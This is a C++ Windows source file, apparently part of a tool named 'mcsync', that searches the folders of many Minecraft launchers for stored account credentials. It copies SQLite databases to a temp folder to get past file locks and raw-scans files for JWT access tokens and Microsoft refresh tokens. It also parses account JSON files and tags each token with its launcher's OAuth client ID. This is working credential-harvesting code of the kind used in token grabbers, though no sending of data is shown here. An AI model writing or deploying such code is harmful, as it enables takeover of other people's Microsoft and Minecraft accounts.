#include "scan.hpp"

#include <windows.h>
#include <shlobj.h>

#include <algorithm>
#include <cctype>
#include <cstdio>
#include <cwchar>
#include <set>
#include <string>
#include <utility>
#include <vector>

#include "config.hpp"
#include "json.hpp"
#include "strutil.hpp"

namespace scan {

namespace {

std::wstring known_folder(REFKNOWNFOLDERID id) {
    PWSTR raw = nullptr;
    if (FAILED(SHGetKnownFolderPath(id, 0, nullptr, &raw))) return {};
    std::wstring out(raw);
    CoTaskMemFree(raw);
    return out;
}

void strip_bom(std::string& data) {
    if (data.size() >= 3 && static_cast<unsigned char>(data[0]) == 0xEF &&
        static_cast<unsigned char>(data[1]) == 0xBB && static_cast<unsigned char>(data[2]) == 0xBF)
        data.erase(0, 3);
}

bool utf16_to_utf8(std::string& data, bool littleEndian) {
    if (data.size() < 4) return false;
    const size_t units = (data.size() - 2) / 2;
    std::wstring w(units, L'\0');
    for (size_t i = 0; i < units; ++i) {
        const unsigned char lo = static_cast<unsigned char>(data[2 + 2 * i]);
        const unsigned char hi = static_cast<unsigned char>(data[3 + 2 * i]);
        w[i] = static_cast<wchar_t>(littleEndian ? (lo | (hi << 8)) : (hi | (lo << 8)));
    }
    if (w.empty()) return false;
    const int need = WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()),
                                         nullptr, 0, nullptr, nullptr);
    if (need <= 0) return false;
    std::string conv(static_cast<size_t>(need), '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()), conv.data(), need,
                        nullptr, nullptr);
    data = std::move(conv);
    return true;
}

// UTF-16 파일을 UTF-8 로 바꾼다. BOM 이 있으면 확정, 없으면 NUL 분포로 추정.
void normalize_encoding(std::string& data) {
    if (data.size() >= 2) {
        const unsigned char b0 = static_cast<unsigned char>(data[0]);
        const unsigned char b1 = static_cast<unsigned char>(data[1]);
        if (b0 == 0xFF && b1 == 0xFE) { utf16_to_utf8(data, true); strip_bom(data); return; }
        if (b0 == 0xFE && b1 == 0xFF) { utf16_to_utf8(data, false); strip_bom(data); return; }
    }
    if (data.size() >= 8) {
        const size_t n = std::min<size_t>(data.size(), 128);
        size_t nul = 0;
        for (size_t i = 0; i < n; ++i) if (data[i] == '\0') ++nul;
        if (nul * 2 >= n) { utf16_to_utf8(data, true); strip_bom(data); return; }
    }
    strip_bom(data);
}

bool read_file(const std::wstring& path, std::string& out, uint64_t& mtime, size_t cap) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;

    LARGE_INTEGER size{};
    FILETIME ft{};
    if (!GetFileSizeEx(h, &size) || !GetFileTime(h, nullptr, nullptr, &ft)) {
        CloseHandle(h);
        return false;
    }
    if (size.QuadPart <= 0 || static_cast<uint64_t>(size.QuadPart) > cap) {
        CloseHandle(h);
        return false;
    }

    ULARGE_INTEGER u{};
    u.LowPart = ft.dwLowDateTime;
    u.HighPart = ft.dwHighDateTime;
    mtime = u.QuadPart;

    out.assign(static_cast<size_t>(size.QuadPart), '\0');
    DWORD got = 0;
    const BOOL ok = ReadFile(h, out.data(), static_cast<DWORD>(out.size()), &got, nullptr);
    CloseHandle(h);
    if (!ok) return false;
    out.resize(got);
    if (out.empty()) return false;

    normalize_encoding(out);
    return !out.empty();
}

unsigned g_copy_seq = 0;

// SQLite 는 실행 중인 앱이 계속 쓰고 있고 최신 값은 -wal 에 있을 수 있다.
// 잠금과 부분 읽기를 피하려고 임시 폴더로 복사한 뒤 복사본만 읽는다.
bool read_sqlite(const std::wstring& path, std::string& out, uint64_t& mtime) {
    wchar_t tmp[MAX_PATH]{};
    if (!GetTempPathW(MAX_PATH, tmp)) return read_file(path, out, mtime, cfg::kMaxDbBytes);

    wchar_t name[96]{};
    swprintf_s(name, L"mcsync_%u_%u.db", static_cast<unsigned>(GetCurrentProcessId()), ++g_copy_seq);
    const std::wstring dst = std::wstring(tmp) + name;

    if (!CopyFileW(path.c_str(), dst.c_str(), FALSE))
        return read_file(path, out, mtime, cfg::kMaxDbBytes);

    const bool ok = read_file(dst, out, mtime, cfg::kMaxDbBytes);
    DeleteFileW(dst.c_str());
    return ok;
}

bool b64url_char(char c) {
    return (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
           c == '-' || c == '_';
}

bool is_jwt(const std::string& s) {
    if (s.size() < cfg::kMinTokenLen || s.size() > 4096) return false;
    int dots = 0;
    for (char c : s) {
        if (c == '.') { ++dots; continue; }
        if (!b64url_char(c)) return false;
    }
    return dots == 2;
}

void raw_jwt_scan(const std::string& data, const std::string& source, uint64_t mtime,
                  std::vector<Candidate>& out) {
    for (size_t i = 0; i + 3 < data.size(); ++i) {
        if (data[i] != 'e' || data[i + 1] != 'y' || data[i + 2] != 'J') continue;

        size_t j = i;
        int dots = 0;
        while (j < data.size() && (b64url_char(data[j]) || data[j] == '.')) {
            if (data[j] == '.') ++dots;
            ++j;
        }
        const size_t len = j - i;
        if (len < cfg::kMinTokenLen || len > 4096 || dots != 2) continue;

        Candidate c;
        c.token = data.substr(i, len);
        c.source = source;
        c.mtime = mtime;
        out.push_back(std::move(c));
        i = j - 1;
    }
}

// MSA 리프레시 토큰은 JWT 가 아니라 M.C5… / M.R3_BAY… 모양이다.
// Modrinth 의 app.db 처럼 SQLite 페이지 안에 박혀 있어도 잡아야 하므로 원시 스캔한다.
void raw_msa_scan(const std::string& data, const std::string& source, uint64_t mtime,
                  std::vector<Candidate>& out) {
    for (size_t i = 0; i + 8 < data.size(); ++i) {
        if (data[i] != 'M' || data[i + 1] != '.') continue;
        if (data[i + 2] != 'C' && data[i + 2] != 'R') continue;

        size_t j = i;
        while (j < data.size()) {
            const char c = data[j];
            const unsigned char u = static_cast<unsigned char>(c);
            if (std::isalnum(u) || c == '.' || c == '_' || c == '-' || c == '!') ++j;
            else break;
        }
        const size_t len = j - i;
        if (len < 100 || len > 4096) continue;

        Candidate c;
        c.refresh = data.substr(i, len);
        c.source = source;
        c.mtime = mtime;
        out.push_back(std::move(c));
        i = j - 1;
    }
}

const js::Value* str_field(const js::Value& v, const char* key) {
    const js::Value* p = v.find(key);
    if (p && p->type == js::Value::Type::Str) return p;
    return nullptr;
}

void walk_json(const js::Value& v, const std::string& source, uint64_t mtime, int depth,
               std::vector<Candidate>& out) {
    if (depth > 48) return;

    if (v.type == js::Value::Type::Obj) {
        std::string refresh;

        // MultiMC 계열은 ygg.accessToken 에 리프레시 토큰을 넣는다.
        if (const js::Value* ygg = v.find("ygg"); ygg && ygg->type == js::Value::Type::Obj) {
            if (const js::Value* t = str_field(*ygg, "accessToken");
                t && t->str.size() >= cfg::kMinTokenLen)
                refresh = t->str;
        }
        if (const js::Value* r = str_field(v, "refreshToken"); r && r->str.size() >= cfg::kMinTokenLen)
            refresh = r->str;
        else if (const js::Value* r2 = str_field(v, "refresh_token");
                 r2 && r2->str.size() >= cfg::kMinTokenLen)
            refresh = r2->str;
        else if (const js::Value* r3 = str_field(v, "msaRefreshToken");
                 r3 && r3->str.size() >= cfg::kMinTokenLen)
            refresh = r3->str;

        std::string token;
        const js::Value* tok = str_field(v, "accessToken");
        if (!tok) tok = str_field(v, "access_token");
        if (!tok) tok = str_field(v, "mcAccessToken");
        if (!tok) tok = str_field(v, "mcToken");
        if (tok && tok->str.size() >= cfg::kMinTokenLen) {
            if (is_jwt(tok->str)) token = tok->str;
            else if (refresh.empty()) refresh = tok->str;  // JWT 가 아니면 리프레시 토큰이다.
        }

        if (!token.empty() || !refresh.empty()) {
            Candidate c;
            c.token = std::move(token);
            c.refresh = std::move(refresh);
            c.source = source;
            c.mtime = mtime;

            if (const js::Value* n = str_field(v, "username")) c.name = n->str;
            if (c.name.empty()) {
                if (const js::Value* n2 = str_field(v, "name")) c.name = n2->str;
            }
            if (c.name.empty()) {
                for (const char* nest : {"minecraftProfile", "profile"}) {
                    const js::Value* p = v.find(nest);
                    if (!p || p->type != js::Value::Type::Obj) continue;
                    if (const js::Value* n3 = str_field(*p, "name")) { c.name = n3->str; break; }
                }
            }
            out.push_back(std::move(c));
        }

        for (const auto& kv : v.obj) walk_json(kv.second, source, mtime, depth + 1, out);
    } else if (v.type == js::Value::Type::Arr) {
        for (const auto& child : v.arr) walk_json(child, source, mtime, depth + 1, out);
    }
}

bool pruned_dir(const std::wstring& nameLower) {
    static const wchar_t* bad[] = {
        L"cache", L"caches", L"logs", L"log", L"natives", L"assets", L"libraries",
        L"versions", L"mods", L"resourcepacks", L"shaderpacks", L"datapacks",
        L"screenshots", L"crash-reports", L"temp", L"tmp", L"node_modules", L".git",
        L"runtime", L"jre", L"java", L"saves", L"backups", L"webcache", L"bin", L"unpacked",
        L"gpucache", L"code cache"
    };
    for (const wchar_t* b : bad) if (nameLower == b) return true;
    return false;
}

// 이름 지정 탐색에서만 건너뛰는 무거운 디렉터리. Electron 계열은 Local Storage 에 토큰을 둘 수 있어
// 여기서는 local storage / session storage 를 제외하지 않는다.
bool sweep_skip_dir(const std::wstring& nameLower) {
    static const wchar_t* bad[] = {
        L"cache", L"caches", L"logs", L"log", L"natives", L"assets", L"libraries",
        L"versions", L"mods", L"resourcepacks", L"shaderpacks", L"saves", L"crash-reports",
        L"node_modules", L".git", L"runtime", L"jre", L"java", L"bin", L"unpacked",
        L"gpucache", L"code cache", L"webcache", L"temp", L"tmp"
    };
    for (const wchar_t* b : bad) if (nameLower == b) return true;
    return false;
}

// 값이 이름으로 확정되는 파일들. 이 이름이면 깊이와 무관하게 확인한다.
bool sweep_name_hit(const std::wstring& nameLower) {
    static const wchar_t* names[] = {
        L"accounts.json", L"account.json", L"accounts.dat", L"credentials.json",
        L"auth.json", L"tokens.json", L"token.json", L"app.db", L"app.db-wal",
        L"accounts.db", L"auth.db", L"launcher_accounts.json"
    };
    for (const wchar_t* n : names) if (nameLower == n) return true;
    return false;
}

struct ScanState {
    std::vector<Candidate> out;
    std::set<std::wstring> seen;  // 소문자 전체 경로. 같은 파일을 두 번 읽지 않는다.
    int files = 0;
    ULONGLONG deadline = 0;

    bool expired() const { return GetTickCount64() > deadline; }
    bool exhausted() const { return files >= cfg::kMaxFilesTotal || expired(); }
};

size_t ext_cap(const std::wstring& nameLower, bool& isDb) {
    const auto dot = nameLower.find_last_of(L'.');
    const std::wstring ext = dot == std::wstring::npos ? L"" : nameLower.substr(dot);
    isDb = ext == L".db" || ext == L".sqlite" || ext == L".sqlite3" || ext == L".db-wal" ||
           ext == L".db-shm";
    if (isDb) return cfg::kMaxDbBytes;
    return ext == L".json" ? cfg::kMaxFileBytes : cfg::kMaxBinaryBytes;
}

void ingest(ScanState& st, const std::wstring& path, const std::string& label,
            const std::string& clientId, bool sqlite) {
    if (!st.seen.insert(su::lower(path)).second) return;
    ++st.files;

    const auto slash = path.find_last_of(L"\\/");
    const std::wstring name = slash == std::wstring::npos ? path : path.substr(slash + 1);
    const std::wstring low = su::lower(name);
    const std::string source = label + ":" + su::narrow(name);

    bool isDb = sqlite;
    const size_t cap = isDb ? cfg::kMaxDbBytes : ext_cap(low, isDb);

    std::string data;
    uint64_t mtime = 0;
    const bool ok = isDb ? read_sqlite(path, data, mtime) : read_file(path, data, mtime, cap);
    if (!ok) return;

    const size_t base = st.out.size();

    if (low.ends_with(L".json")) {
        js::Value v;
        if (js::parse(data, v)) walk_json(v, source, mtime, 0, st.out);
    }
    raw_jwt_scan(data, source, mtime, st.out);
    raw_msa_scan(data, source, mtime, st.out);

    if (!clientId.empty())
        for (size_t i = base; i < st.out.size(); ++i) st.out[i].clientId = clientId;
}

struct Provider {
    std::wstring root;
    const char* label = "";
    const char* clientId = "";
    int depth = 2;
    bool sweep = false;
};

struct Target {
    std::wstring path;
    const char* label = "";
    const char* clientId = "";
    bool sqlite = false;
};

void walk_dir(ScanState& st, const Provider& p, const std::wstring& dir, int depth,
              int storeStart) {
    if (depth > p.depth) return;
    if (st.files - storeStart >= cfg::kMaxFilesPerStore || st.exhausted()) return;

    WIN32_FIND_DATAW fd{};
    HANDLE h = FindFirstFileW((dir + L"\\*").c_str(), &fd);
    if (h == INVALID_HANDLE_VALUE) return;

    do {
        if (st.files - storeStart >= cfg::kMaxFilesPerStore || st.exhausted()) break;
        const std::wstring name = fd.cFileName;
        if (name == L"." || name == L"..") continue;

        const std::wstring full = dir + L"\\" + name;
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            if (pruned_dir(su::lower(name))) continue;
            walk_dir(st, p, full, depth + 1, storeStart);
            continue;
        }
        ingest(st, full, p.label, p.clientId, false);
    } while (FindNextFileW(h, &fd));

    FindClose(h);
}

// 이름으로만 훑는다. 깊이가 깊거나 파일 수가 많은 클라이언트 디렉터리에서
// accounts.json 이 엉뚱한 하위 폴더에 있어도 잡기 위한 보조 패스.
void sweep_dir(ScanState& st, const Provider& p, const std::wstring& dir, int depth,
               int storeStart) {
    if (depth > cfg::kNameSweepDepth) return;
    if (st.files - storeStart >= cfg::kMaxFilesPerStore || st.exhausted()) return;

    WIN32_FIND_DATAW fd{};
    HANDLE h = FindFirstFileW((dir + L"\\*").c_str(), &fd);
    if (h == INVALID_HANDLE_VALUE) return;

    do {
        if (st.files - storeStart >= cfg::kMaxFilesPerStore || st.exhausted()) break;
        const std::wstring name = fd.cFileName;
        if (name == L"." || name == L"..") continue;

        const std::wstring full = dir + L"\\" + name;
        const std::wstring low = su::lower(name);

        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            if (sweep_skip_dir(low)) continue;
            sweep_dir(st, p, full, depth + 1, storeStart);
            continue;
        }
        if (!sweep_name_hit(low)) continue;

        bool isDb = false;
        ext_cap(low, isDb);
        ingest(st, full, p.label, p.clientId, isDb);
    } while (FindNextFileW(h, &fd));

    FindClose(h);
}

bool dir_exists(const std::wstring& p) {
    const DWORD a = GetFileAttributesW(p.c_str());
    return a != INVALID_FILE_ATTRIBUTES && (a & FILE_ATTRIBUTE_DIRECTORY);
}

bool file_exists(const std::wstring& p) {
    const DWORD a = GetFileAttributesW(p.c_str());
    return a != INVALID_FILE_ATTRIBUTES && !(a & FILE_ATTRIBUTE_DIRECTORY);
}

// 확정 경로. 존재하는 것만, 중복 없이. 일반 순회보다 먼저 처리한다.
std::vector<Target> build_targets() {
    const std::wstring roaming = known_folder(FOLDERID_RoamingAppData);
    const std::wstring local = known_folder(FOLDERID_LocalAppData);
    const std::wstring profile = known_folder(FOLDERID_Profile);

    std::vector<Target> targets;
    auto add = [&targets](std::wstring path, const char* label, const char* clientId, bool sqlite) {
        if (path.empty() || !file_exists(path)) return;
        const std::wstring key = su::lower(path);
        for (const auto& t : targets) if (su::lower(t.path) == key) return;
        targets.push_back(Target{std::move(path), label, clientId, sqlite});
    };

    // Lunar: 프로필 루트. 계정 파일은 settings\game\accounts.json 하나뿐이다.
    add(profile + L"\\.lunarclient\\settings\\game\\accounts.json", "lunar", cfg::kMsaClientIdLunar, false);
    add(profile + L"\\.lunarclient\\accounts.json", "lunar", cfg::kMsaClientIdLunar, false);

    // Badlion: Roaming 바로 아래. 파일 형식은 미확인이라 원시 스캔까지 함께 돌린다.
    add(roaming + L"\\Badlion Client\\accounts.json", "badlion", cfg::kMsaClientIdBadlion, false);

    // Feather(구)와 Dawn: 둘 다 Roaming/프로필 양쪽을 본다.
    add(roaming + L"\\.feather\\accounts.json", "feather", cfg::kMsaClientIdFeather, false);
    add(profile + L"\\.feather\\accounts.json", "feather", cfg::kMsaClientIdFeather, false);
    add(profile + L"\\.dawn\\accounts.json", "dawn", cfg::kMsaClientIdDawn, false);
    add(profile + L"\\.dawn\\accounts\\accounts.json", "dawn", cfg::kMsaClientIdDawn, false);
    add(roaming + L"\\.dawn\\accounts.json", "dawn", cfg::kMsaClientIdDawn, false);
    add(roaming + L"\\Dawn\\accounts.json", "dawn", cfg::kMsaClientIdDawn, false);
    add(local + L"\\Dawn\\accounts.json", "dawn", cfg::kMsaClientIdDawn, false);

    // Modrinth: JSON 이 아니라 SQLite. 토큰은 minecraft_users 테이블에 평문이고 최신 값은 -wal 에 있다.
    add(roaming + L"\\ModrinthApp\\app.db", "modrinth", "", true);
    add(roaming + L"\\ModrinthApp\\app.db-wal", "modrinth", "", true);
    add(roaming + L"\\com.modrinth.theseus\\app.db", "modrinth", "", true);
    add(roaming + L"\\com.modrinth.theseus\\app.db-wal", "modrinth", "", true);

    return targets;
}

// 탐지 대상 목록. 존재하는 디렉터리만, 중복 없이.
std::vector<Provider> build_stores() {
    const std::wstring roaming = known_folder(FOLDERID_RoamingAppData);
    const std::wstring local = known_folder(FOLDERID_LocalAppData);
    const std::wstring profile = known_folder(FOLDERID_Profile);

    std::vector<Provider> stores;

    auto add = [&stores](std::wstring root, const char* label, const char* clientId, int depth,
                         bool sweep) {
        if (root.empty() || !dir_exists(root)) return;
        const std::wstring key = su::lower(root);
        for (const auto& s : stores) if (su::lower(s.root) == key) return;
        stores.push_back(Provider{std::move(root), label, clientId, depth, sweep});
    };

    add(roaming + L"\\.minecraft", "official", "", 3, false);
    add(profile + L"\\.minecraft", "official-legacy", "", 3, false);

    add(roaming + L"\\PrismLauncher", "prism", "", 2, false);
    add(roaming + L"\\MultiMC", "multimc", "", 2, false);
    add(roaming + L"\\PolyMC", "polymc", "", 2, false);
    add(roaming + L"\\PollyMC", "pollymc", "", 2, false);

    add(roaming + L"\\ModrinthApp", "modrinth", "", 2, true);
    add(roaming + L"\\com.modrinth.theseus", "modrinth", "", 2, true);

    add(profile + L"\\.lunarclient", "lunar", cfg::kMsaClientIdLunar, 3, true);

    add(profile + L"\\.dawn", "dawn", cfg::kMsaClientIdDawn, 3, true);
    add(roaming + L"\\.dawn", "dawn", cfg::kMsaClientIdDawn, 3, true);
    add(roaming + L"\\Dawn", "dawn", cfg::kMsaClientIdDawn, 3, true);
    add(local + L"\\.dawn", "dawn", cfg::kMsaClientIdDawn, 3, true);
    add(local + L"\\Dawn", "dawn", cfg::kMsaClientIdDawn, 3, true);

    add(roaming + L"\\.feather", "feather", cfg::kMsaClientIdFeather, 3, true);
    add(profile + L"\\.feather", "feather", cfg::kMsaClientIdFeather, 3, true);
    add(roaming + L"\\Badlion Client", "badlion", cfg::kMsaClientIdBadlion, 3, true);

    add(roaming + L"\\CurseForge", "curseforge", "", 3, false);
    add(roaming + L"\\TLauncher", "tlauncher", "", 2, false);
    add(roaming + L"\\ATLauncher", "atlauncher", "", 3, false);
    add(roaming + L"\\TechnicLauncher", "technic", "", 3, false);
    add(roaming + L"\\GDLauncher", "gdlauncher", "", 3, false);

    if (!local.empty()) {
        WIN32_FIND_DATAW fd{};
        HANDLE h = FindFirstFileW((local + L"\\Packages\\*").c_str(), &fd);
        if (h != INVALID_HANDLE_VALUE) {
            do {
                if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
                const std::wstring nm = fd.cFileName;
                if (nm == L"." || nm == L"..") continue;
                if (su::lower(nm).find(L"4297127d64ec6") == std::wstring::npos) continue;
                const std::wstring pkg = local + L"\\Packages\\" + nm;
                add(pkg + L"\\LocalCache\\Roaming\\.minecraft", "official-store", "", 3, false);
                add(pkg + L"\\LocalState", "official-store", "", 3, false);
            } while (FindNextFileW(h, &fd));
            FindClose(h);
        }
    }

    static const wchar_t* hints[] = {
        L"minecraft", L"lunar", L"badlion", L"prism", L"multimc", L"modrinth",
        L"curseforge", L"dawn", L"feather", L"launcher", L"atlauncher", L"technic",
        L"pollymc", L"gdlauncher"
    };

    for (const std::wstring& base : {roaming, local}) {
        if (base.empty()) continue;
        WIN32_FIND_DATAW fd{};
        HANDLE h = FindFirstFileW((base + L"\\*").c_str(), &fd);
        if (h == INVALID_HANDLE_VALUE) continue;
        do {
            if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
            const std::wstring nm = fd.cFileName;
            if (nm == L"." || nm == L"..") continue;
            const std::wstring low = su::lower(nm);
            bool hit = false;
            for (const wchar_t* hint : hints) {
                if (low.find(hint) != std::wstring::npos) { hit = true; break; }
            }
            if (!hit) continue;
            add(base + L"\\" + nm, "fallback", "", 2, false);

            WIN32_FIND_DATAW sd{};
            HANDLE sh = FindFirstFileW((base + L"\\" + nm + L"\\*").c_str(), &sd);
            if (sh == INVALID_HANDLE_VALUE) continue;
            do {
                if (!(sd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
                const std::wstring sn = sd.cFileName;
                if (sn == L"." || sn == L"..") continue;
                add(base + L"\\" + nm + L"\\" + sn, "fallback", "", 2, false);
            } while (FindNextFileW(sh, &sd));
            FindClose(sh);
        } while (FindNextFileW(h, &fd));
        FindClose(h);
    }

    return stores;
}

} // namespace

std::vector<Candidate> collect(std::vector<StoreStat>* stats) {
    ScanState st;
    st.deadline = GetTickCount64() + cfg::kScanBudgetMs;

    // 1) 확정 경로 먼저. 예산과 순서에 관계없이 항상 처리된다.
    for (const auto& t : build_targets()) {
        if (st.expired()) break;
        const int beforeFiles = st.files;
        const size_t before = st.out.size();
        ingest(st, t.path, t.label, t.clientId, t.sqlite);
        if (stats)
            stats->push_back(StoreStat{t.path, t.label,
                                       static_cast<size_t>(st.files - beforeFiles),
                                       st.out.size() - before});
    }

    // 2) 일반 순회. 스토어마다 자기 예산을 갖는다.
    for (const auto& s : build_stores()) {
        if (st.exhausted()) break;
        const int storeStart = st.files;
        const size_t before = st.out.size();
        walk_dir(st, s, s.root, 0, storeStart);
        if (s.sweep) sweep_dir(st, s, s.root, 0, storeStart);
        if (stats)
            stats->push_back(StoreStat{s.root, s.label,
                                       static_cast<size_t>(st.files - storeStart),
                                       st.out.size() - before});
    }
    return st.out;
}

std::wstring probe_report() {
    std::wstring out;
    const std::vector<Target> targets = build_targets();
    const std::vector<Provider> stores = build_stores();

    out += std::wstring(L"targets=") + std::to_wstring(targets.size()) +
           L" stores=" + std::to_wstring(stores.size()) + L"\r\n\r\n";

    auto describe = [&out](const std::wstring& path, const std::wstring& label, bool isTarget) {
        std::wstring line = std::wstring(isTarget ? L"[T] " : L"    ") + path +
                            L"  [" + label + L"]";
        if (!file_exists(path)) { out += line + L"  (missing)\r\n"; return; }

        WIN32_FILE_ATTRIBUTE_DATA fa{};
        if (GetFileAttributesExW(path.c_str(), GetFileExInfoStandard, &fa))
            line += std::wstring(L"  ") +
                    std::to_wstring((static_cast<uint64_t>(fa.nFileSizeHigh) << 32) |
                                    fa.nFileSizeLow) + L"B";

        std::string head;
        uint64_t mtime = 0;
        if (read_file(path, head, mtime, cfg::kMaxDbBytes)) {
            line += head.find("eyJ") != std::string::npos ? L"  [JWT]" : L"  [no-jwt]";
            line += head.find("M.C") != std::string::npos ||
                    head.find("M.R3") != std::string::npos ? L"[MSA]" : L"[no-msa]";
            line += L"  head=";
            wchar_t hex[4]{};
            const size_t n = std::min<size_t>(head.size(), 16);
            for (size_t i = 0; i < n; ++i) {
                swprintf_s(hex, L"%02x", static_cast<unsigned char>(head[i]));
                line += hex;
            }
        } else {
            line += L"  (read failed or over cap)";
        }
        out += line + L"\r\n";
    };

    out += L"== 확정 경로 ==\r\n";
    for (const auto& t : targets) describe(t.path, su::widen(t.label), true);
    out += L"\r\n";

    for (const auto& s : stores) {
        if (out.size() > 60000) { out += L"... (truncated)\r\n"; break; }
        out += s.root + L"  [" + su::widen(s.label) + L"]\r\n";

        WIN32_FIND_DATAW fd{};
        HANDLE h = FindFirstFileW((s.root + L"\\*").c_str(), &fd);
        if (h == INVALID_HANDLE_VALUE) { out += L"    (unreadable)\r\n\r\n"; continue; }

        int files = 0;
        int shown = 0;
        do {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            ++files;
            if (shown >= 25) continue;

            const std::wstring nm = fd.cFileName;
            const std::wstring low = su::lower(nm);
            const bool interesting = low.ends_with(L".json") || low.ends_with(L".db") ||
                                     low.ends_with(L".db-wal") || low.ends_with(L".dat") ||
                                     low.find(L"account") != std::wstring::npos ||
                                     low.find(L"token") != std::wstring::npos ||
                                     low.find(L"credential") != std::wstring::npos;
            if (!interesting) continue;
            ++shown;
            describe(s.root + L"\\" + nm, su::widen(s.label), false);
        } while (FindNextFileW(h, &fd));
        FindClose(h);

        out += std::wstring(L"    files=") + std::to_wstring(files) + L"\r\n\r\n";
    }
    return out;
}

} // namespace scan